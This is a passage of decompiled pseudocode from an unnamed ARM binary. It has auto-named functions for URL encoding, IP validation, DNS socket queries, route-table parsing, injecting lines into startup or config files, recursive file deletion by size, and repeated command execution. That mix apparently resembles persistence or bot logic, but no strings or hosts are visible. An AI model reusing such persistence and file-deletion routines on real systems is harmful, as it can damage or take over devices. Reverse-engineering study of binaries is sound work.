    *DAT_000156b4 = iVar2;
    *piVar1 = iVar3;
    if (iVar3 == 0) {
      return 0;
    }
  }
  *piVar1 = iVar3 + -1;
  return 1;
}

// ---------------------------------------------------------
// Function: FUN_000156b8 @ 000156b8
// ---------------------------------------------------------

void FUN_000156b8(uint param_1,undefined4 param_2)

{
  int iVar1;
  uint uVar2;
  uint uVar3;
  
  uVar3 = param_1 >> 8 & 0xff;
  uVar2 = param_1 >> 0x10 & 0xff;
  iVar1 = FUN_000152bc();
  if (iVar1 == 0) {
    FUN_00029a24(param_2,DAT_00015730,param_1 >> 0x18,uVar2,uVar3,param_1 & 0xff);
  }
  else {
    FUN_00029a24(param_2,DAT_00015730,param_1 & 0xff,uVar3,uVar2,param_1 >> 0x18);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_00015734 @ 00015734
// ---------------------------------------------------------

void FUN_00015734(int param_1,int param_2,int param_3)

{
  undefined1 *puVar1;
  int iVar2;
  undefined1 local_1b;
  undefined1 local_1a;
  undefined1 local_19;
  
  if (0 < param_3) {
    iVar2 = 0;
    do {
      puVar1 = (undefined1 *)(iVar2 + param_1);
      local_19 = 0;
      local_1b = 0;
      local_1a = 0;
      iVar2 = iVar2 + 1;
      FUN_00029a24(&local_1b,DAT_000157a0,*puVar1);
      thunk_FUN_00036770(param_2,&local_1b,2);
      param_2 = param_2 + 2;
    } while (iVar2 != param_3);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_000157a4 @ 000157a4
// ---------------------------------------------------------

void FUN_000157a4(int param_1)

{
  byte bVar1;
  byte bVar2;
  int iVar3;
  uint uVar4;
  uint uVar5;
  int iVar6;
  int iVar7;
  int iVar8;
  bool bVar9;
  bool bVar10;
  byte local_228 [516];
  
  iVar3 = FUN_0002c960();
  if (iVar3 < 1) {
    iVar7 = 0;
  }
  else {
    iVar6 = 0;
    iVar8 = 0;
    do {
      while( true ) {
        bVar2 = *(byte *)(iVar6 + param_1);
        uVar5 = (uint)bVar2;
        uVar4 = uVar5 - 0x61;
        bVar10 = 0x18 < uVar4;
        bVar9 = uVar4 == 0x19;
        if (0x19 < uVar4) {
          bVar10 = 8 < uVar5 - 0x30;
          bVar9 = uVar5 - 0x30 == 9;
        }
        if (bVar10 && !bVar9) break;
LAB_00015850:
        iVar6 = iVar6 + 1;
        iVar7 = iVar8 + 1;
        local_228[iVar8] = bVar2;
        iVar8 = iVar7;
        if (iVar3 == iVar6) goto LAB_00015864;
      }
      bVar9 = 0x2e < uVar5;
      if (uVar5 != 0x2f) {
        bVar9 = 0x18 < uVar5 - 0x41;
      }
      if (!bVar9 || (uVar5 == 0x2f || uVar5 - 0x41 == 0x19)) goto LAB_00015850;
      if (uVar5 == 0x2e) goto LAB_00015850;
      local_228[iVar8] = 0x25;
      bVar1 = FUN_00015310(bVar2 >> 4);
      local_228[iVar8 + 1] = bVar1;
      bVar2 = FUN_00015310(uVar5 + (uint)(bVar2 >> 4) * -0x10);
      iVar6 = iVar6 + 1;
      iVar7 = iVar8 + 3;
      local_228[iVar8 + 2] = bVar2;
      iVar8 = iVar7;
    } while (iVar3 != iVar6);
  }
LAB_00015864:
  local_228[iVar7] = 0;
  FUN_0002cb54(param_1,local_228);
  return;
}

// ---------------------------------------------------------
// Function: FUN_0001588c @ 0001588c
// ---------------------------------------------------------

int FUN_0001588c(undefined4 param_1)

{
  undefined4 local_18;
  undefined4 local_14;
  int local_10;
  int local_c;
  
  local_18 = 0;
  local_c = 0;
  local_10 = 0;
  local_14 = 0;
  FUN_0002b728(param_1,DAT_00015920,&local_c,&local_10,&local_14,&local_18);
  if ((((local_c == 0 || local_c == 0xff) || (local_c == 0x7f)) || (local_c == 0xef)) ||
     (local_c - 0xe0U < 0x10)) {
    local_10 = 0;
  }
  else if (local_c == 0xa9) {
    local_10 = local_10 + -0xfe;
    if (local_10 != 0) {
      local_10 = 1;
    }
  }
  else {
    local_10 = 1;
  }
  return local_10;
}

// ---------------------------------------------------------
// Function: FUN_00015924 @ 00015924
// ---------------------------------------------------------

undefined4 FUN_00015924(undefined4 param_1)

{
  uint *puVar1;
  int iVar2;
  undefined4 uVar3;
  uint local_24;
  undefined1 auStack_20 [4];
  undefined1 auStack_1c [4];
  undefined1 auStack_18 [4];
  char local_14;
  char local_13;
  char local_12;
  undefined1 auStack_11 [5];
  
  iVar2 = FUN_0002b728(param_1,DAT_000159d0,&local_24,&local_14,auStack_20,&local_13,auStack_1c,
                       &local_12,auStack_18,auStack_11);
  if ((((iVar2 == 7) && (local_14 == '.')) && (local_13 == '.')) && (local_12 == '.')) {
    iVar2 = 0;
    do {
      puVar1 = (uint *)(iVar2 + (int)&local_24);
      iVar2 = iVar2 + 4;
      if (0xff < *puVar1) goto LAB_00015978;
    } while (iVar2 != 0x10);
    uVar3 = 1;
  }
  else {
LAB_00015978:
    uVar3 = 0;
  }
  return uVar3;
}

// ---------------------------------------------------------
// Function: FUN_000159d4 @ 000159d4
// ---------------------------------------------------------

undefined4 FUN_000159d4(void)

{
  int iVar1;
  undefined4 uVar2;
  int iVar3;
  undefined4 uVar4;
  undefined1 auStack_34 [4];
  undefined4 local_30;
  undefined4 local_24;
  undefined4 local_20;
  undefined4 local_1c;
  undefined4 local_18;
  undefined4 local_14 [2];
  
  iVar1 = FUN_0002f5b8(2,2,0);
  if (iVar1 == -1) {
    uVar2 = 0;
  }
  else {
    uVar2 = 0;
    local_20 = 0;
    local_24 = 2;
    local_1c = 0;
    local_18 = 0;
    local_20 = FUN_0002e92c(DAT_00015ab0);
    local_24 = CONCAT22(0x3500,(undefined2)local_24);
    FUN_00010fe4(iVar1,&local_24,0x10,5);
    local_14[0] = 0x10;
    iVar3 = FUN_0002f198(iVar1,auStack_34,local_14);
    if (iVar3 == -1) {
      FUN_00032800(iVar1);
    }
    else {
      uVar2 = FUN_0002e910(local_30);
      FUN_0002e910(local_30);
      uVar4 = FUN_0002c960();
      thunk_FUN_00036770(DAT_00015ab4,uVar2,uVar4);
      FUN_00032800(iVar1);
      uVar2 = 1;
    }
  }
  return uVar2;
}

// ---------------------------------------------------------
// Function: FUN_00015ab8 @ 00015ab8
// ---------------------------------------------------------

undefined4 FUN_00015ab8(undefined4 param_1)

{
  int iVar1;
  undefined4 uVar2;
  int iVar3;
  undefined4 uVar4;
  undefined1 auStack_160 [256];
  undefined4 local_60;
  undefined4 local_5c;
  undefined4 local_58;
  undefined4 local_54;
  undefined1 auStack_50 [16];
  undefined1 auStack_40 [16];
  int local_30;
  int local_2c [2];
  
  local_54 = 0;
  local_60 = 0;
  local_5c = 0;
  local_58 = 0;
  iVar1 = FUN_000296c0(DAT_00015c5c,DAT_00015c58);
  if (iVar1 == 0) {
    uVar2 = 0xffffffff;
  }
  else {
    FUN_0002b934(auStack_160,0x100,iVar1);
    do {
      iVar3 = FUN_0002b934(auStack_160,0x100,iVar1);
      if (iVar3 == 0) goto LAB_00015c40;
      iVar3 = FUN_0002b728(auStack_160,DAT_00015c60,auStack_40,local_2c,&local_30);
    } while ((iVar3 != 3) || (local_2c[0] != 0));
    FUN_000156b8(local_30,&local_60);
    FUN_0002c8a0(param_1,0,0x10);
    uVar2 = FUN_0002c960(&local_60);
    thunk_FUN_00036770(param_1,&local_60,uVar2);
    uVar2 = FUN_000296c0(DAT_00015c5c,DAT_00015c58);
    do {
      do {
        iVar3 = FUN_0002b934(auStack_160,0x100,uVar2);
        if (iVar3 == 0) goto LAB_00015c38;
        iVar3 = FUN_0002b728(auStack_160,DAT_00015c60,auStack_50,local_2c,&local_30);
      } while (((iVar3 != 3) || (local_30 != 0)) ||
              (iVar3 = FUN_0002c940(auStack_40,auStack_50), iVar3 != 0));
      FUN_000156b8(local_2c[0],&local_60);
      iVar3 = FUN_0001588c(&local_60);
    } while (iVar3 == 0);
    FUN_0002c8a0(param_1,0,0x10);
    uVar4 = FUN_0002c960(&local_60);
    thunk_FUN_00036770(param_1,&local_60,uVar4);
LAB_00015c38:
    FUN_00029390(uVar2);
LAB_00015c40:
    FUN_00029390(iVar1);
    uVar2 = 0;
  }
  return uVar2;
}

// ---------------------------------------------------------
// Function: FUN_00015c64 @ 00015c64
// ---------------------------------------------------------

void FUN_00015c64(int param_1,undefined4 param_2,undefined4 param_3)

{
  bool bVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  undefined1 *puVar6;
  undefined1 auStack_128 [260];
  
  iVar2 = FUN_0002c960(param_2);
  iVar3 = FUN_0002c960(param_3);
  FUN_0002c8a0(auStack_128,0,0x100);
  puVar6 = auStack_128;
  bVar1 = false;
  iVar5 = param_1;
  while( true ) {
    iVar4 = FUN_0002ce60(iVar5,param_2);
    if (iVar4 == 0) break;
    FUN_0002cc88(puVar6,iVar5);
    FUN_0002cb54(puVar6 + (iVar4 - iVar5),param_3);
    bVar1 = true;
    puVar6 = puVar6 + (iVar4 - iVar5) + iVar3;
    iVar5 = iVar4 + iVar2;
  }
  FUN_0002cb54();
  if (bVar1) {
    FUN_0002cb54(param_1,auStack_128);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_00015d24 @ 00015d24
// ---------------------------------------------------------

undefined4 FUN_00015d24(void)

{
  int iVar1;
  int iVar2;
  undefined4 uVar3;
  undefined8 uVar4;
  
  uVar4 = FUN_000296c0(DAT_00015db0,DAT_00015db4);
  iVar1 = (int)uVar4;
  uVar3 = (int)((ulonglong)uVar4 >> 0x20);
  if (iVar1 == 0) {
    uVar3 = 0;
  }
  else {
    do {
      iVar2 = FUN_0002b830(iVar1,uVar3);
      if (iVar2 != 0) {
        uVar3 = 0;
        goto LAB_00015d90;
      }
      FUN_0002b934(DAT_00015db8,0x400,iVar1);
      iVar2 = FUN_0002ce60(DAT_00015db8,DAT_00015dbc);
      uVar3 = DAT_00015dc0;
    } while ((iVar2 == 0) ||
            (uVar4 = FUN_0002ce60(DAT_00015db8), uVar3 = (undefined4)((ulonglong)uVar4 >> 0x20),
            (int)uVar4 == 0));
    uVar3 = 1;
LAB_00015d90:
    FUN_00029390(iVar1);
  }
  return uVar3;
}

// ---------------------------------------------------------
// Function: FUN_00015dc4 @ 00015dc4
// ---------------------------------------------------------

void FUN_00015dc4(undefined4 param_1)

{
  int iVar1;
  undefined4 uVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  undefined1 auStack_418 [1024];
  
  iVar1 = FUN_00028494(DAT_00015f04,2);
  uVar2 = DAT_00015f04;
  if (((iVar1 == 0) || (iVar1 = FUN_00028494(DAT_00015f08,2), uVar2 = DAT_00015f08, iVar1 == 0)) &&
     (iVar1 = FUN_000296c0(uVar2,DAT_00015f0c), iVar1 != 0)) {
    iVar5 = 0;
    do {
      iVar3 = FUN_0002b934(auStack_418,0x400,iVar1);
      if (iVar3 == 0) goto LAB_00015ed4;
      iVar3 = FUN_0002c960(auStack_418);
      iVar4 = FUN_0002ce60(auStack_418,param_1);
      if ((iVar4 != 0) && (iVar4 = FUN_0002ca64(auStack_418,0x23), iVar4 == 0)) goto LAB_00015ec0;
      iVar4 = FUN_0002ce60(auStack_418,DAT_00015f10);
      iVar5 = iVar5 + iVar3;
    } while ((iVar4 == 0) || (iVar4 = FUN_0002ca64(auStack_418,0x23), iVar4 != 0));
    iVar5 = FUN_000296e0(iVar1,(iVar5 - iVar3) + -1,0);
    if (iVar5 < 0) {
LAB_00015ed4:
      FUN_000296e0(iVar1,0,2);
      FUN_000299f4(iVar1,DAT_00015f14,param_1,DAT_00015f1c);
      FUN_00029390(iVar1);
    }
    else {
      FUN_000299f4(iVar1,DAT_00015f14,param_1,DAT_00015f18);
LAB_00015ec0:
      FUN_00029390(iVar1);
    }
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_00015f20 @ 00015f20
// ---------------------------------------------------------

void FUN_00015f20(undefined4 param_1,undefined4 param_2)

{
  bool bVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  undefined1 *puVar6;
  int iVar7;
  int iVar8;
  undefined1 auStack_428 [1028];
  
  iVar2 = FUN_00028494(param_1,2);
  if ((iVar2 == 0) && (iVar2 = FUN_000296c0(param_1,DAT_00016118), iVar2 != 0)) {
    iVar5 = 0;
    iVar7 = 0;
    iVar8 = 0;
    bVar1 = false;
LAB_00015f80:
    iVar3 = FUN_0002b934(auStack_428,0x400,iVar2);
    if (iVar3 != 0) {
      while( true ) {
        iVar3 = FUN_0002c960(auStack_428);
        iVar4 = FUN_0002ce60(auStack_428,param_2);
        if ((iVar4 != 0) && (iVar4 = FUN_0002ca64(auStack_428,0x23), iVar4 == 0)) goto LAB_000160c4;
        iVar4 = FUN_0002ce60(auStack_428,DAT_0001611c);
        if (iVar4 != 0) {
          iVar4 = 1;
        }
        if (iVar8 != 0) {
          iVar4 = 0;
        }
        iVar7 = iVar7 + iVar3;
        if (iVar4 != 0) {
          iVar7 = (iVar7 - iVar3) + -1;
          FUN_0002cb54(&stack0xffaffbd8,auStack_428);
          iVar8 = iVar7;
        }
        if (iVar8 < 1) break;
        iVar5 = 1;
        do {
          iVar3 = FUN_0002b934(&stack0xffaffbd8 + iVar5 * 0x400,0x400,iVar2);
          if (iVar3 == 0) goto LAB_00015f80;
          iVar5 = iVar5 + 1;
        } while (iVar5 != 0x1400);
        iVar3 = FUN_0002b934(auStack_428,0x400,iVar2);
        bVar1 = true;
        if (iVar3 == 0) goto LAB_0001604c;
      }
      goto LAB_00015f80;
    }
LAB_0001604c:
    if (!bVar1) {
      if (iVar8 < 1) {
        FUN_000296e0(iVar2,0,2);
        FUN_000299f4(iVar2,DAT_00016120,param_2,DAT_00016128);
      }
      else {
        FUN_000296e0(iVar2,iVar8,0);
        FUN_000299f4(iVar2,DAT_00016120,param_2,DAT_00016124);
        if (0 < iVar5) {
          puVar6 = &stack0xffaffbd8;
          iVar7 = 0;
          do {
            iVar7 = iVar7 + 1;
            FUN_0002ba50(puVar6,iVar2);
            puVar6 = puVar6 + 0x400;
          } while (iVar7 != iVar5);
        }
        FUN_000299f4(iVar2,DAT_00016120,param_2,DAT_00016128);
      }
    }
LAB_000160c4:
    FUN_00029390(iVar2);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0001612c @ 0001612c
// ---------------------------------------------------------

undefined4 FUN_0001612c(undefined4 param_1,undefined4 param_2)

{
  int iVar1;
  int iVar2;
  int iVar3;
  undefined4 uVar4;
  int iVar5;
  undefined1 auStack_818 [1024];
  undefined1 auStack_418 [1024];
  
  iVar1 = FUN_000290e0();
  if (iVar1 == 0) {
    uVar4 = 0;
  }
  else {
    while (iVar2 = FUN_00029254(iVar1), iVar2 != 0) {
      iVar5 = iVar2 + 0xb;
      iVar3 = FUN_0002c940(iVar5,DAT_000162ec);
      if ((iVar3 != 0) && (iVar3 = FUN_0002c940(iVar5,DAT_000162f0), iVar3 != 0)) {
        if (*(char *)(iVar2 + 10) == '\b') {
          iVar2 = FUN_0002ce10(iVar5,0x2e);
          if ((iVar2 != 0) && (iVar2 = FUN_0002c940(iVar2,DAT_00016314), iVar2 == 0)) {
            FUN_0002c8a0(auStack_818,0,0x400);
            FUN_00029a24(auStack_818,DAT_00016318,param_1,iVar5);
            FUN_00015f20(auStack_818,param_2);
          }
        }
        else if (*(char *)(iVar2 + 10) == '\x04') {
          FUN_0002c8a0(auStack_418,0,0x400);
          FUN_0002cb54(auStack_418,param_1);
          iVar2 = FUN_0002c960(auStack_418);
          thunk_FUN_00036770(auStack_418 + iVar2,DAT_000162f4,2);
          FUN_0002ca3c(auStack_418,iVar5);
          iVar2 = FUN_0002ce60(auStack_418,DAT_000162f8);
          if ((((iVar2 == 0) && (iVar2 = FUN_0002ce60(auStack_418,DAT_000162fc), iVar2 == 0)) &&
              (iVar2 = FUN_0002ce60(auStack_418,DAT_00016300), iVar2 == 0)) &&
             (((iVar2 = FUN_0002ce60(auStack_418,DAT_00016304), iVar2 == 0 &&
               (iVar2 = FUN_0002ce60(auStack_418,DAT_00016308), iVar2 == 0)) &&
              ((iVar2 = FUN_0002ce60(auStack_418,DAT_0001630c), iVar2 == 0 &&
               (iVar2 = FUN_0002ce60(auStack_418,DAT_00016310), iVar2 == 0)))))) {
            FUN_0001612c(auStack_418,param_2);
          }
        }
      }
    }
    FUN_00028f00(iVar1);
    uVar4 = 1;
  }
  return uVar4;
}

// ---------------------------------------------------------
// Function: FUN_0001631c @ 0001631c
// ---------------------------------------------------------

void FUN_0001631c(undefined4 param_1)

{
  int iVar1;
  
  FUN_0003377c(DAT_00016494);
  FUN_0003377c(DAT_00016498);
  FUN_0003377c(DAT_0001649c);
  FUN_0003377c(DAT_000164a0);
  FUN_0003377c(DAT_000164a4);
  FUN_0003377c(DAT_000164a8);
  FUN_0003377c(DAT_000164ac);
  FUN_0003377c(DAT_000164b0);
  FUN_0003377c(DAT_000164b4);
  FUN_0003377c(DAT_000164b8);
  FUN_0003377c(DAT_000164bc);
  FUN_0003377c(DAT_000164c0);
  FUN_0003377c(DAT_000164c4);
  FUN_0003377c(DAT_000164c8);
  FUN_0001612c(DAT_000164cc,param_1);
  iVar1 = FUN_00028494(DAT_000164d0,0);
  if ((iVar1 != 0) && (iVar1 = FUN_000296c0(DAT_000164d0,DAT_000164dc), iVar1 != 0)) {
    FUN_000299f4(iVar1,DAT_000164e4,DAT_000164e8,DAT_000164ec,param_1,DAT_000164e0);
    FUN_00029390(iVar1);
  }
  iVar1 = FUN_00028494(DAT_000164d4,0);
  if ((iVar1 != 0) && (iVar1 = FUN_000296c0(DAT_000164d4,DAT_000164dc), iVar1 != 0)) {
    FUN_000299f4(iVar1,DAT_000164e4,DAT_000164e8,DAT_000164ec,param_1,DAT_000164e0);
    FUN_00029390(iVar1);
  }
  iVar1 = FUN_00028494(DAT_000164d8,0);
  if ((iVar1 != 0) && (iVar1 = FUN_000296c0(DAT_000164d8,DAT_000164dc), iVar1 != 0)) {
    FUN_000299f4(iVar1,DAT_000164e4,DAT_000164e8,DAT_000164ec,param_1,DAT_000164e0);
    FUN_00029390(iVar1);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_000164f0 @ 000164f0
// ---------------------------------------------------------

undefined4 FUN_000164f0(undefined4 param_1)

{
  int iVar1;
  undefined1 auStack_60 [44];
  undefined4 local_34;
  
  iVar1 = FUN_00028ad8(param_1,auStack_60);
  if (iVar1 < 0) {
    local_34 = 0;
  }
  return local_34;
}

// ---------------------------------------------------------
// Function: FUN_00016518 @ 00016518
// ---------------------------------------------------------

undefined4 FUN_00016518(undefined4 param_1,uint param_2)

{
  int iVar1;
  int iVar2;
  int iVar3;
  undefined4 uVar4;
  uint uVar5;
  int iVar6;
  undefined1 auStack_270 [300];
  undefined1 auStack_144 [300];
  
  iVar1 = FUN_000290e0();
  if (iVar1 == 0) {
    uVar4 = 0;
  }
  else {
    while( true ) {
      iVar2 = FUN_00029254(iVar1);
      iVar6 = iVar2 + 0xb;
      if (iVar2 == 0) break;
      iVar3 = FUN_0002c940(iVar6);
      if (((iVar3 != 0) && (iVar3 = FUN_0002c940(iVar6,DAT_00016668), iVar3 != 0)) &&
         (iVar3 = FUN_0002c940(iVar6,DAT_0001666c), iVar3 != 0)) {
        if (*(char *)(iVar2 + 10) == '\b') {
          FUN_0002c8a0(auStack_270,0,300);
          FUN_0002cb54(auStack_270,param_1);
          iVar2 = FUN_0002c960(auStack_270);
          thunk_FUN_00036770(auStack_270 + iVar2,DAT_00016670,2);
          FUN_0002ca3c(auStack_270,iVar6);
          uVar5 = FUN_000164f0(auStack_270);
          if (param_2 <= uVar5) {
            FUN_00029920(auStack_270);
          }
        }
        else if (*(char *)(iVar2 + 10) == '\x04') {
          FUN_0002c8a0(auStack_144,0,300);
          FUN_0002cb54(auStack_144,param_1);
          iVar2 = FUN_0002c960(auStack_144);
          thunk_FUN_00036770(auStack_144 + iVar2,DAT_00016670,2);
          FUN_0002ca3c(auStack_144,iVar6);
          FUN_00016518(auStack_144,param_2);
        }
      }
    }
    FUN_00028f00(iVar1,DAT_00016664);
    uVar4 = 1;
  }
  return uVar4;
}

// ---------------------------------------------------------
// Function: FUN_00016674 @ 00016674
// ---------------------------------------------------------

undefined4 FUN_00016674(undefined4 param_1,undefined4 param_2,int param_3)

{
  int iVar1;
  int iVar2;
  undefined4 uVar3;
  uint uVar4;
  undefined4 local_82c;
  undefined1 auStack_828 [1024];
  undefined1 auStack_428 [256];
  undefined1 auStack_328 [256];
  undefined1 auStack_228 [256];
  undefined1 auStack_128 [260];
  
  local_82c = param_1;
  iVar1 = FUN_000296c0(DAT_000167ec,DAT_000167f0);
  if (iVar1 == 0) {
    uVar3 = 0;
  }
  else {
LAB_000166a8:
    do {
      do {
        do {
          iVar2 = FUN_0002b934(auStack_828,0x400,iVar1);
          if (iVar2 == 0) {
            FUN_00029390(iVar1);
            return 0;
          }
          iVar2 = FUN_0002c960(auStack_828);
          auStack_828[iVar2 + -1] = 0;
          iVar2 = FUN_0002b728(auStack_828,DAT_000167f4,auStack_128,auStack_228,auStack_328,
                               auStack_428);
        } while (iVar2 != 4);
        uVar3 = FUN_0002c960(auStack_428);
        iVar2 = FUN_0002c9c0(auStack_428,uVar3,DAT_000167f8,2);
      } while (iVar2 == 0);
      uVar4 = FUN_0002c960(param_2);
      if (uVar4 < 3) {
        uVar3 = FUN_0002c960(auStack_128);
        iVar2 = FUN_0002c9c0(auStack_128,uVar3,DAT_000167fc,5);
        if (iVar2 == 0) goto LAB_00016764;
        uVar3 = FUN_0002c960(auStack_128);
        iVar2 = FUN_0002c9c0(auStack_128,uVar3,DAT_00016800,3);
        if (iVar2 == 0) goto LAB_00016764;
        uVar3 = FUN_0002c960(auStack_228);
      }
      else {
LAB_00016764:
        iVar2 = FUN_0002c940(param_2,auStack_328);
        if (iVar2 != 0) goto LAB_000166a8;
        uVar3 = FUN_0002c960(auStack_228);
      }
      thunk_FUN_00036770(local_82c,auStack_228,uVar3);
      param_3 = param_3 + -1;
    } while (param_3 != 0);
    uVar3 = 1;
  }
  return uVar3;
}

// ---------------------------------------------------------
// Function: FUN_00016804 @ 00016804
// ---------------------------------------------------------

void FUN_00016804(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  int iVar1;
  int iVar2;
  undefined4 in_stack_00004bf8;
  undefined4 local_10;
  undefined4 uStack_c;
  undefined4 uStack_8;
  undefined4 uStack_4;
  
  local_10 = param_1;
  uStack_c = param_2;
  uStack_8 = param_3;
  uStack_4 = param_4;
  iVar1 = FUN_000296c0(in_stack_00004bf8,DAT_00016874);
  if ((iVar1 != 0) && (iVar2 = FUN_0002bc98(&local_10,0x4c08,1,iVar1), iVar2 == 1)) {
    FUN_00029390(iVar1);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_00016878 @ 00016878
// ---------------------------------------------------------

void FUN_00016878(undefined4 param_1,undefined4 param_2)

{
  int iVar1;
  int iVar2;
  
  iVar1 = FUN_000296c0(param_1,DAT_000168cc);
  if ((iVar1 != 0) && (iVar2 = FUN_0002bb6c(param_2,0x4c08,1,iVar1), iVar2 == 1)) {
    FUN_00029390(iVar1);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_000168d0 @ 000168d0
// ---------------------------------------------------------

undefined4 FUN_000168d0(undefined4 param_1,undefined4 param_2)

{
  undefined4 uVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  
  uVar1 = FUN_0002f808(0x1000);
  iVar2 = FUN_000296c0(param_1,DAT_00016974);
  if (iVar2 != 0) {
    iVar3 = FUN_000296c0(param_2,DAT_00016978);
    iVar4 = iVar3;
    while (iVar4 != 0) {
      iVar4 = FUN_0002bb6c(uVar1,1,0x1000,iVar2);
      if (iVar4 < 1) {
        FUN_000308a4(uVar1,iVar4,1,iVar3);
        FUN_00029390(iVar2);
        FUN_00029390(iVar3);
        return 1;
      }
      iVar4 = FUN_0002bc98();
    }
  }
  return 0;
}

// ---------------------------------------------------------
// Function: FUN_0001697c @ 0001697c
// ---------------------------------------------------------

void FUN_0001697c(undefined4 param_1)

{
  undefined4 *puVar1;
  int iVar2;
  undefined4 uVar3;
  undefined4 uVar4;
  undefined4 uVar5;
  undefined4 local_40 [10];
  
  iVar2 = FUN_00028494(DAT_00016ad0,0);
  uVar5 = DAT_00016ad0;
  if (iVar2 != 0) {
    uVar5 = DAT_00016ad4;
  }
  iVar2 = FUN_00028494(DAT_00016ad8,2);
  uVar4 = DAT_00016ad8;
  if ((iVar2 == 0) || (iVar2 = FUN_00028494(DAT_00016adc,2), uVar4 = DAT_00016adc, iVar2 == 0)) {
    local_40[0] = 0;
    local_40[1] = 0;
    local_40[2] = 0;
    local_40[3] = 0;
    local_40[4] = 0;
    local_40[5] = 0;
    local_40[6] = 0;
    local_40[7] = 0;
    local_40[8] = 0;
    local_40[9] = 0;
    uVar3 = FUN_0002c960(uVar4);
    thunk_FUN_00036770(local_40,uVar4,uVar3);
    iVar2 = FUN_0002c960(uVar4);
    thunk_FUN_00036770((int)local_40 + iVar2,DAT_00016ae0,10);
    iVar2 = FUN_00028494(local_40,0);
    if ((iVar2 != 0) || (iVar2 = FUN_00028494(local_40,2), iVar2 == 0)) {
      iVar2 = FUN_000296c0(local_40,DAT_00016ae4);
      if (iVar2 != 0) {
        FUN_000299f4(iVar2,DAT_00016af0,DAT_00016af4,uVar5,DAT_00016ae8,param_1,DAT_00016aec);
        FUN_00029390(iVar2);
      }
      puVar1 = DAT_00016af8;
      FUN_0002850c(local_40,*DAT_00016af8);
      FUN_000168d0(local_40,DAT_00016afc);
      FUN_0002850c(DAT_00016afc,*puVar1);
    }
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_00016b00 @ 00016b00
// ---------------------------------------------------------

void FUN_00016b00(undefined4 param_1)

{
  int iVar1;
  
  FUN_0003377c(DAT_00016b98);
  FUN_0003377c(DAT_00016b9c);
  FUN_0003377c(DAT_00016ba0);
  FUN_0003377c(DAT_00016ba4);
  iVar1 = FUN_00028494(DAT_00016ba8,0);
  if (iVar1 == 0) {
    FUN_0003377c(DAT_00016bac);
    FUN_0003377c(DAT_00016bb0);
    FUN_000168d0(param_1,DAT_00016bb4);
    FUN_0003377c(DAT_00016bb8);
    FUN_0003377c(DAT_00016bbc);
    FUN_0003377c(DAT_00016bc0);
    FUN_0003377c(DAT_00016bc4);
    FUN_0003377c(DAT_00016bc8);
    FUN_0003377c(DAT_00016bcc);
    FUN_0003377c(DAT_00016bd0);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_00016bd4 @ 00016bd4
// ---------------------------------------------------------

bool FUN_00016bd4(undefined4 param_1,undefined4 param_2)

{
  int iVar1;
  undefined4 uVar2;
  undefined1 auStack_c [4];
  
  iVar1 = FUN_0000f998(param_1,param_2,DAT_00016c34,DAT_00016c38,auStack_c);
  if (iVar1 != 0) {
    FUN_0002c8a0(DAT_00016c3c,0,0x100);
    uVar2 = FUN_0002c960(iVar1);
    thunk_FUN_00036770(DAT_00016c3c,iVar1,uVar2);
  }
  return iVar1 != 0;
}

// ---------------------------------------------------------
// Function: FUN_00016c40 @ 00016c40
// ---------------------------------------------------------

undefined1 * FUN_00016c40(undefined4 param_1,undefined4 param_2)

{
  undefined1 *puVar1;
  undefined1 auStack_c [8];
  
  puVar1 = (undefined1 *)FUN_0000f998(param_1,param_2,DAT_00016c88,DAT_00016c8c,auStack_c);
  if (puVar1 != (undefined1 *)0x0) {
    *DAT_00016c90 = *puVar1;
    FUN_000155d0(1);
    puVar1 = (undefined1 *)0x1;
  }
  return puVar1;
}

// ---------------------------------------------------------
// Function: FUN_00016c94 @ 00016c94
// ---------------------------------------------------------

undefined4 FUN_00016c94(undefined4 param_1,undefined4 param_2)

{
  undefined4 *puVar1;
  int iVar2;
  int iVar3;
  undefined4 uVar4;
  int iVar5;
  undefined1 auStack_14 [4];
  
  iVar2 = FUN_0000f998(param_1,param_2,DAT_00016d94,DAT_00016d98,auStack_14);
  if (iVar2 == 0) {
    uVar4 = 0;
  }
  else {
    iVar3 = FUN_00027bb4(iVar2);
    if ((iVar3 < 1) || (iVar3 = FUN_00027bb4(iVar2), puVar1 = DAT_00016d9c, 0x11 < iVar3)) {
      uVar4 = 1;
    }
    else {
      *DAT_00016d9c = 0;
      puVar1[1] = 0;
      puVar1[2] = 0;
      puVar1[3] = 0;
      *(undefined2 *)(puVar1 + 4) = 0;
      for (iVar3 = 0; iVar5 = FUN_00027bb4(iVar2), iVar3 < iVar5; iVar3 = iVar3 + 1) {
        *(undefined1 *)(iVar3 + (int)puVar1) = *(undefined1 *)(iVar3 + iVar2);
      }
      iVar2 = FUN_00030fa0();
      if (iVar2 == ((int)((longlong)DAT_00016da0 * (longlong)iVar2 >> 0x24) - (iVar2 >> 0x1f)) *
                   0x32) {
        uVar4 = FUN_00027bb4(DAT_00016da8);
        FUN_00015420(DAT_00016da4,DAT_00016da8,uVar4);
      }
      uVar4 = FUN_00027bb4(DAT_00016d9c);
      FUN_00015420(DAT_00016da4,DAT_00016d9c,uVar4);
      uVar4 = 1;
    }
  }
  return uVar4;
}

// ---------------------------------------------------------
// Function: FUN_00016dac @ 00016dac
// ---------------------------------------------------------

undefined4 FUN_00016dac(undefined4 param_1,int param_2,int param_3,int param_4)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  undefined4 local_28;
  int local_24;
  
  iVar1 = FUN_00028b7c(0);
  FUN_0002c8a0(param_3,0,param_4);
  iVar2 = FUN_00028794(&local_28);
  if (-1 < iVar2) {
    iVar2 = FUN_0003210c();
    if (-1 < iVar2) {
      if (iVar2 == 0) {
        FUN_00032800(local_28);
        if (local_24 != 1) {
          iVar1 = FUN_0002854c(local_24,1);
          if (iVar1 != 1) {
            return 0xffffffff;
          }
          FUN_00032800(local_24);
        }
